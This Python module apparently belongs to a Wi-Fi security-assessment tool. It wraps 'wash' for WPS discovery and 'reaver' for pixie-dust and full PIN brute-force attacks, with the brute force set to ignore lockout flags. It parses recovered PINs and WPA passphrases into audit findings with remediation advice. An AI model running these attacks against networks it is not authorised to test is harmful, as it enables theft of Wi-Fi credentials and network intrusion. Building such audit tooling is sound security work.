"""WPS discovery, pixie dust and full PIN brute force.

Three modules share the ``wps`` feature: ``wash`` lists WPS-enabled APs and
their lock state, ``reaver -K 1`` runs the fast offline pixie-dust attack, and
``wps-brute`` runs the slower online PIN attack with lock/rate-limit handling.
The parsers understand reaver's verbose output, including failures.
"""

from __future__ import annotations

import re
import time
from typing import Dict, List

from ..findings import Finding
from ..runner import Command, Result
from .base import Module, ModuleContext, TargetModule

PIN_RE = re.compile(r"WPS PIN:\s*'?([0-9]{4,8})'?")
PSK_RE = re.compile(r"WPA PSK:\s*'?(.+?)'?\s*$", re.MULTILINE)
SSID_RE = re.compile(r"AP SSID:\s*'?(.+?)'?\s*$", re.MULTILINE)


def parse_wash(text: str) -> List[dict]:
    networks: List[dict] = []
    for line in text.splitlines():
        parts = line.split()
        if len(parts) < 5 or ":" not in parts[0]:
            continue
        bssid = parts[0]
        if len(bssid.split(":")) != 6:
            continue
        networks.append(
            {
                "bssid": bssid,
                "channel": parts[1],
                "signal": parts[2],
                "wps": parts[3],
                "locked": parts[4],
                "vendor": parts[5] if len(parts) > 5 else "",
                "essid": " ".join(parts[6:]) if len(parts) > 6 else "",
            }
        )
    return networks


def parse_reaver(text: str) -> Dict[str, object]:
    """Turn reaver's verbose output into a structured result."""
    lowered = text.lower()
    pin = PIN_RE.search(text)
    psk = PSK_RE.search(text)
    ssid = SSID_RE.search(text)
    return {
        "pin": pin.group(1) if pin else "",
        "psk": psk.group(1).strip() if psk else "",
        "ssid": ssid.group(1).strip() if ssid else "",
        "locked": "wps locked" in lowered or "detected ap rate limiting" in lowered,
        "rate_limited": "rate limiting" in lowered or "wps lock" in lowered,
        "associated": "associated with" in lowered or "trying pin" in lowered,
        "failed": "failed to associate" in lowered or "pin not found" in lowered,
    }


class WpsScanModule(Module):
    name = "wps"
    description = "Find WPS-enabled access points with wash"
    feature = "wps"
    requires = ("wash",)

    def plan(self, ctx: ModuleContext) -> List[Command]:
        output = ctx.path(f"wash-{time.strftime('%Y%m%d-%H%M%S')}.txt")
        ctx.wash_output = output  # type: ignore[attr-defined]
        return [
            Command(
                ["wash", "-i", ctx.config.interface, "-o", str(output)],
                timeout=ctx.config.limit("capture_seconds"),
                note="wash WPS discovery",
            )
        ]

    def interpret(self, ctx: ModuleContext, results: List[Result]) -> List[Finding]:
        if ctx.config.dry_run:
            return []
        output = getattr(ctx, "wash_output")
        text = output.read_text(encoding="utf-8", errors="replace") if output.exists() else (results[0].stdout if results else "")
        networks = parse_wash(text)
        if output.exists():
            ctx.register_capture("wash-output", output)
        findings = []
        for network in networks:
            if "lock" not in network["locked"].lower() or "no" in network["locked"].lower():
                findings.append(
                    Finding(
                        severity="high",
                        title=f"WPS enabled: {network['essid'] or network['bssid']}",
                        detail=(
                            f"{network['bssid']} channel {network['channel']} advertises WPS "
                            f"({network['wps']}, locked: {network['locked']}). Disable WPS or prefer WPA3."
                        ),
                        target=network["bssid"],
                        evidence=network["wps"],
                    )
                )
            else:
                findings.append(
                    Finding(
                        severity="info",
                        title=f"WPS locked: {network['essid'] or network['bssid']}",
                        detail=f"{network['bssid']} advertises WPS but reports itself locked ({network['wps']}).",
                        target=network["bssid"],
                        evidence=network["wps"],
                    )
                )
        return findings


class WpsPixieModule(TargetModule):
    name = "wps-pixie"
    description = "Pixie-dust WPS PIN recovery with reaver"
    feature = "wps"
    requires = ("reaver",)

    def plan(self, ctx: ModuleContext) -> List[Command]:
        target = ctx.target
        assert target is not None
        log = ctx.path(f"reaver-{target.bssid.replace(':', '')}.log")
        ctx.log(f"wps-pixie: attacking {target.bssid} on channel {target.channel}")
        return [
            Command(
                [
                    "reaver",
                    "-i",
                    ctx.config.interface,
                    "-b",
                    target.bssid,
                    "-c",
                    str(target.channel or "1"),
                    "-K",
                    "1",
                    "-vv",
                    "-o",
                    str(log),
                ],
                timeout=min(600.0, ctx.config.limit("capture_seconds") * 5),
                note="reaver pixie dust (-K 1)",
            )
        ]

    def interpret(self, ctx: ModuleContext, results: List[Result]) -> List[Finding]:
        if ctx.config.dry_run or not results:
            return []
        parsed = parse_reaver(f"{results[0].stdout}\n{results[0].stderr}")
        if not parsed["pin"] and not parsed["psk"]:
            return []
        return [
            Finding(
                severity="critical",
                title="WPS PIN recovered (pixie dust)",
                detail=(
                    f"PIN {parsed['pin'] or 'recovered'} for {ctx.target.bssid}. "
                    "The WPS implementation is vulnerable; disable WPS."
                ),
                target=ctx.target.bssid if ctx.target else "",
                evidence=f"PSK length {len(str(parsed['psk']))}" if parsed["psk"] else "PIN only",
            )
        ]


class WpsBruteModule(TargetModule):
    name = "wps-brute"
    description = "Full WPS PIN brute force with reaver (lock/rate-limit aware)"
    feature = "wps"
    requires = ("reaver",)

    def plan(self, ctx: ModuleContext) -> List[Command]:
        target = ctx.target
        assert target is not None
        log = ctx.path(f"reaver-brute-{target.bssid.replace(':', '')}.log")
        delay = ctx.options.get("wps_delay", "1")
        pin_timeout = ctx.options.get("wps_timeout", "300")
        ctx.log(f"wps-brute: brute forcing {target.bssid} (delay {delay}s)")
        return [
            Command(
                [
                    "reaver",
                    "-i",
                    ctx.config.interface,
                    "-b",
                    target.bssid,
                    "-c",
                    str(target.channel or "1"),
                    "-L",  # ignore the lock flag: try anyway, reaver backs off itself
                    "-N",  # ignore NACK
                    "-d",
                    str(delay),
                    "-T",
                    str(pin_timeout),
                    "-vv",
                    "-o",
                    str(log),
                ],
                timeout=min(3600.0, ctx.config.limit("crack_timeout")),
                note=f"reaver PIN brute force (delay {delay}s)",
            )
        ]

    def interpret(self, ctx: ModuleContext, results: List[Result]) -> List[Finding]:
        if ctx.config.dry_run or not results:
            return []
        result = results[0]
        text = f"{result.stdout}\n{result.stderr}"
        log = ctx.output_dir / f"reaver-brute-{ctx.target.bssid.replace(':', '')}.log" if ctx.target else None
        if log and log.exists():
            text += "\n" + log.read_text(encoding="utf-8", errors="replace")
        parsed = parse_reaver(text)
        target = ctx.target.bssid if ctx.target else ""
        findings: List[Finding] = []
        if parsed["pin"]:
            findings.append(
                Finding(
                    severity="critical",
                    title="WPS PIN recovered (brute force)",
                    detail=(
                        f"PIN {parsed['pin']} recovered for {target}. Anyone within range can "
                        "recover the WPA passphrase; disable WPS."
                    ),
                    target=target,
                    evidence="reaver PIN brute force",
                )
            )
        if parsed["psk"]:
            findings.append(
                Finding(
                    severity="critical",
                    title="WPA passphrase recovered from WPS",
                    detail="The WPS PIN exposed the WPA passphrase. Rotate the PSK and disable WPS.",
                    target=target,
                    evidence=f"PSK length {len(str(parsed['psk']))}",
                )
            )
        if not parsed["pin"] and parsed["locked"]:
            findings.append(
                Finding(
                    severity="medium",
                    title="WPS lockout / rate limiting detected",
                    detail=(
                        "The AP locks WPS after failed attempts. This blocks brute force, which is good, "
                        "but WPS should be disabled entirely."
                    ),
                    target=target,
                )
            )
        if not parsed["pin"] and not parsed["locked"] and parsed["failed"]:
            findings.append(
                Finding(
                    severity="low",
                    title="WPS brute force made no progress",
                    detail="The AP did not associate or rejected every PIN; check the capture window and adapter.",
                    target=target,
                )
            )
        return findings
